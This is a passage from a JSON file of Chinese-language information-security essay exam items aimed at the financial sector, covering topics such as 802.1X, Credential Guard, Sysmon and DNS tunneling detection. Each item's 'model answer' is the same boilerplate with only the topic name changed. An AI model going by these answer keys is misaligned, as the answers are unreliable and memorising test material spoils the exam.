SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：身分治理 (SSPR 釣魚防範)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 236,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網路存取控制 (802.1X 與 EAP-TLS)",
      "stem": "詳述企業有線與無線網路部署 802.1X 搭配 NPS/RADIUS 與電腦憑證 (EAP-TLS) 進行端點身分鑑別之流程。",
      "keyPoints": [
        "關鍵考點一：針對【網路存取控制 (802.1X 與 EAP-TLS)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網路存取控制 (802.1X 與 EAP-TLS) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【網路存取控制 (802.1X 與 EAP-TLS)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：網路存取控制 (802.1X 與 EAP-TLS)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 237,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "瀏覽器安全 (擴充功能白名單)",
      "stem": "剖析惡意瀏覽器 Extension 竊取 Session Cookie 之威脅，並說明透過 GPO 設定 ExtensionInstallBlocklist 之管理實務。",
      "keyPoints": [
        "關鍵考點一：針對【瀏覽器安全 (擴充功能白名單)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 瀏覽器安全 (擴充功能白名單) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【瀏覽器安全 (擴充功能白名單)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：瀏覽器安全 (擴充功能白名單)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 238,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點憑證防護 (LSA Protection & Credential Guard)",
      "stem": "說明 Windows 核心保護 LSASS.exe 記憶體的兩大機制：LSA Protection (RunAsPPL) 與 Credential Guard (基於 VBS) 之配置要點。",
      "keyPoints": [
        "關鍵考點一：針對【端點憑證防護 (LSA Protection & Credential Guard)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點憑證防護 (LSA Protection & Credential Guard) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點憑證防護 (LSA Protection & Credential Guard)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點憑證防護 (LSA Protection & Credential Guard)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 239,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "防毒技術演進 (NGAV 啟發式分析)",
      "stem": "對比傳統靜態簽章特徵防毒與次世代防毒 (NGAV) 在行為監控、機器學習與動態沙箱之零日威脅偵測差異。",
      "keyPoints": [
        "關鍵考點一：針對【防毒技術演進 (NGAV 啟發式分析)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 防毒技術演進 (NGAV 啟發式分析) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【防毒技術演進 (NGAV 啟發式分析)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：防毒技術演進 (NGAV 啟發式分析)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 240,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "軟體白名單架構 (WDAC 與 AppLocker 整合)",
      "stem": "分析企業端點如何結合 WDAC (核心層程式碼完整性) 與 AppLocker (彈性規則) 打造立體軟體白名單防禦網。",
      "keyPoints": [
        "關鍵考點一：針對【軟體白名單架構 (WDAC 與 AppLocker 整合)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 軟體白名單架構 (WDAC 與 AppLocker 整合) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【軟體白名單架構 (WDAC 與 AppLocker 整合)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：軟體白名單架構 (WDAC 與 AppLocker 整合)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 241,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "進階日誌規劃 (Sysmon 實務)",
      "stem": "說明微軟 Sysinternals Sysmon 關鍵事件 (Event ID 1, 3, 7, 10, 11) 在威脅搜捕與端點可視性中之配置指引。",
      "keyPoints": [
        "關鍵考點一：針對【進階日誌規劃 (Sysmon 實務)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 進階日誌規劃 (Sysmon 實務) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【進階日誌規劃 (Sysmon 實務)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：進階日誌規劃 (Sysmon 實務)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 242,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "威脅隔離分析 (Windows Sandbox)",
      "stem": "探討 Windows Sandbox 之 Hyper-V 輕量化虛擬隔離架構在安全分析未知郵件附件時之實務應用。",
      "keyPoints": [
        "關鍵考點一：針對【威脅隔離分析 (Windows Sandbox)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 威脅隔離分析 (Windows Sandbox) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【威脅隔離分析 (Windows Sandbox)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：威脅隔離分析 (Windows Sandbox)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 243,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "行動端點管理 (Intune 遠端合規與抹除)",
      "stem": "說明 Microsoft Intune 針對差旅或遺失公務筆電發動選擇性抹除 (Wipe / Retire) 之流程與防洩保全。",
      "keyPoints": [
        "關鍵考點一：針對【行動端點管理 (Intune 遠端合規與抹除)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 行動端點管理 (Intune 遠端合規與抹除) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【行動端點管理 (Intune 遠端合規與抹除)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：行動端點管理 (Intune 遠端合規與抹除)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 244,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "內網橫向防禦 (微切分與 Private VLAN)",
      "stem": "闡述 OA 辦公環境交換器啟用 Private VLAN (PVLAN) 與主機防火牆限制 Client-to-Client 連線之微切分效益。",
      "keyPoints": [
        "關鍵考點一：針對【內網橫向防禦 (微切分與 Private VLAN)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 內網橫向防禦 (微切分與 Private VLAN) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【內網橫向防禦 (微切分與 Private VLAN)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：內網橫向防禦 (微切分與 Private VLAN)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 245,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網路威脅防禦 (DNS Tunneling 偵測)",
      "stem": "分析攻擊者利用 DNS TXT 查詢穿透邊界外洩機密之特徵（超長子網域、高熵值），並提出 DNS Proxy 攔截手段。",
      "keyPoints": [
        "關鍵考點一：針對【網路威脅防禦 (DNS Tunneling 偵測)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 網路威脅防禦 (DNS Tunneling 偵測) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
